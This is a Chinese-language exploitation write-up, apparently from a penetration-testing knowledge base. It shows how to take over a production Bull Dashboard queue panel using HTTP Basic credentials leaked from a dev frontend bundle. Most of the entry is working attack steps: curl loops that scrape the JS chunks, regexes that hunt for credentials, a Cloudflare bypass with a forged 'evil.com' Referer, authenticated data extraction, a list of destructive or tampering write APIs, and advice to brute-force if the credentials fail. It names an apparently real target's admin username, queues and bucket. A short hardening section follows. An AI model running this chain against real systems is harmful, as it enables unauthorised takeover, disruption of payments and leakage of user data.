# Bull Dashboard 生产任务调度后台：前端硬编码 HTTP Basic 凭据（dev→prod 复用）

## 一、漏洞形态
- 生产队列调度面板 `https://dashboard.<主域>/dashboard` 只有一层 **HTTP Basic** 鉴权（无 MFA、无 IP 白名单、无 SSO）。
- 该 Basic 凭据（`username=havanaAdminJob`、`password=<REDACTED>`）以**明文常量**写死在 `bo-dev.<主域>` 的前端 JS chunk 里：
  ```
  ... username:"havanaAdminJob",password:"<REDACTED>" ...
  ```
- dev 与 prod 两套环境**复用同一凭据**，dev 前端泄漏 = prod 后台沦陷。
- 面板服务端未置只读：`readOnlyMode=false`、`allowRetries=true`，写 API 全开。

## 二、前置条件
1. 能访问目标主域/其 dev 子域，取到前端 chunk（build 产物常把 Basic 头写进 axios 拦截器或 admin 常量）。
2. 目标 dashboard 子域前置 Cloudflare 时，需能绕过其访问规则：CF 只校验 **Referer 是否包含主域子串**，
   伪造 `Referer: https://<任意host>/<主域>` 即可直达源站（详见知识库 id=819，本条目是其「下一步」）。
3. 一个浏览器 User-Agent（部分目标会按 UA 拦 curl）。

## 三、复现链（实测）
### 1. 凭据定位（dev 前端）
```
# 从 bo-dev 首页拿到 chunk 清单后全量下载
for f in $(grep -oE '/static/js/[^"]+\.js' dev_index.html); do
  curl -sk "https://bo-dev.<主域>$f" -o "chunks/$(basename $f)"
done
grep -ohE 'havanaAdminJob.{0,120}' chunks/*.js
# → username:"havanaAdminJob",password:"<REDACTED>"
```
可复用正则：
```
grep -ohE '(username|user|login)\s*:\s*"[^"]{1,40}"\s*,\s*(password|pass|pwd)\s*:\s*"[^"]{1,60}"' chunks/*.js
grep -ohE 'Authorization\s*:\s*"Basic [A-Za-z0-9+/=]{8,}"' chunks/*.js
```

### 2. 基线 / 绕过
```
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' https://dashboard.<主域>/dashboard
# 无凭据：401（空体 + www-authenticate: Basic）
# 若 403 + 约 5667B：加 -H 'Referer: https://evil.com/<主域>' 先过 CF
```

### 3. 凭据生效
```
curl -sk -u 'havanaAdminJob:<REDACTED>' \
  -H 'Referer: https://<主域>/' \
  https://dashboard.<主域>/dashboard -o dash.html -w '%{http_code} %{size_download}\n'
# → 200 2051B，<title>Bull Dashboard</title>，x-powered-by: Express
```

### 4. 队列枚举（写权限判据）
```
GET /dashboard/api/queues?activeQueue=AgentCommission-Queue&status=latest&page=1&jobsPerPage=20
Authorization: Basic <base64>
→ 200 JSON：16 个队列 + counts，readOnlyMode:false，allowRetries:true
```
实测 16 个队列：`Bonus-Queue / Optimove-Crm / AgentCommission-Queue / LoadGame-Queue /
DailyStats-Queue / DailyUserStats-Queue / Optimove-Bonus / free-Spin-Queue / daily-deposit-Queue /
monthly-deposit-Queue / weekly-deposit-Queue / reporting-refresh-Queue / new-game-category-queue /
game-reporting-refresh-Queue / download-csv-report-queue / Tournament-Queue`

### 5. 任务 payload（数据面）
```
GET /dashboard/api/queues/download-csv-report-queue/31
→ 200 {"data":{"reportName":"getBankingTransaction",...},
        "adminId":1,"adminUserName":"<admin>","adminEmail":"<REDACTED_EMAIL>"}
```
单个 job 详情里另有：
- 玩家 `userId`、第三方 CRM `customerID`（Optimove）；
- 失败任务 `stacktrace` 含容器内绝对路径 `/home/node/app/dist/src/...`；
- 内部 S3 桶名（如 `rover-optimove.s3.us-east-1.amazonaws.com`）与内部资源路径。

### 6. 后端指纹
```
GET /dashboard/api/redis/stats
→ 200 {"version":"7.0.7","mode":"standalone","port":6379,
        "os":"Amazon ElastiCache","clients":{"connected":261,"blocked":160}}
```

### 7. 写 API（能力已确认，未在生产批量执行）
`add-job`、`retry`、`promote`、`clean`、`pause`、`resume`、`empty`、`update-data`。
- `empty` / `clean` 会清队列，`pause` 会停业务任务（佣金结算、日报、存款统计等）；
- `update-data` 可篡改待执行任务的参数（如金额类 job 的 payload）——在授权范围内评估影响即可。

## 四、判据
- 401（空体）→ 证明确有 Basic 面；带凭据 **200 + Bull Dashboard 标题** → 凭据有效。
- `readOnlyMode:false` → 面板允许写；`allowRetries:true` → 可重放历史任务。
- 无凭据访问 `/dashboard/api/*`、`/dashboard/static/main.*.js` 均 401，带凭据 200 → 非路径绕过，是凭据生效。

## 五、失败时的常见原因
1. **CF 仍 403**：Referer 用了 `https://bo.<主域>/` 但规则只认路径子串 → 换成 `https://evil.com/<主域>`；curl 也可能因 UA 被拦，补 Chrome UA。
2. **代理出口漂移**：同一请求经过不同 CF 边缘结果不一致 → `--noproxy '*'` 或 `--resolve <host>:443:<源站IP>` 固定。
3. **密码被 shell 吃掉**：`$`、`#`、`*` 在双引号/未引号时会被展开 → `-u 'user:pa$$word'` 用单引号，或 `printf '%s'` 拼接。
4. **dev 凭据与 prod 不同**：说明做了环境隔离，去 prod 自己的 chunk、运维 wiki、CI 产物里找，或转 Basic 爆破（弱用户名 admin/havanaAdmin*）。
5. **对方已轮换**：凭据虽是硬编码，但重新部署可改；以面板 200 且能读到队列为准，不要以「chunk 里有字符串」当结论。

## 六、边界（实测未拿到的东西，别误判）
- 16 个队列中**没有 payout / withdrawal / 提现 / 代付队列**，无法直接由此发起出款；
- 面板未泄露 DB/Redis 连接串、商户号、签名密钥/证书；
- 因此该漏洞的价值是「生产调度面接管 + 内部数据泄漏 + 任务干扰能力」，**不等于**资金面打通。

## 七、与相近条目的区别
- 知识库 id=819（`cf-waf-referer-substring-bypass-cron-scheduler-dashboard`）：只解决 **CF 绕过**，
  止步于 `/dashboard` 401；本条是其后续——**凭据从 dev bundle 获得、prod 复用**，拿到 200 与全部队列数据/写 API。
  实战顺序：先 819 过 CF，再本条进面板。
- 通用「前端硬编码凭据」条目（如 id=127）讲的是共享钥匙/密钥库枚举；本条对象是 Bull 队列面板的 HTTP Basic。

## 八、加固建议（供报告用）
- 面板不要用共享静态 Basic，改 SSO + 短时 token + IP 白名单；
- 前端永远不要携带任何后端管理凭据（哪怕是 dev 环境）；
- Bull Dashboard 生产部署置 `readOnlyMode=true`，写操作走单独审批通道；
- Redis 不要对面板暴露 `/redis/stats` 一类元信息接口。
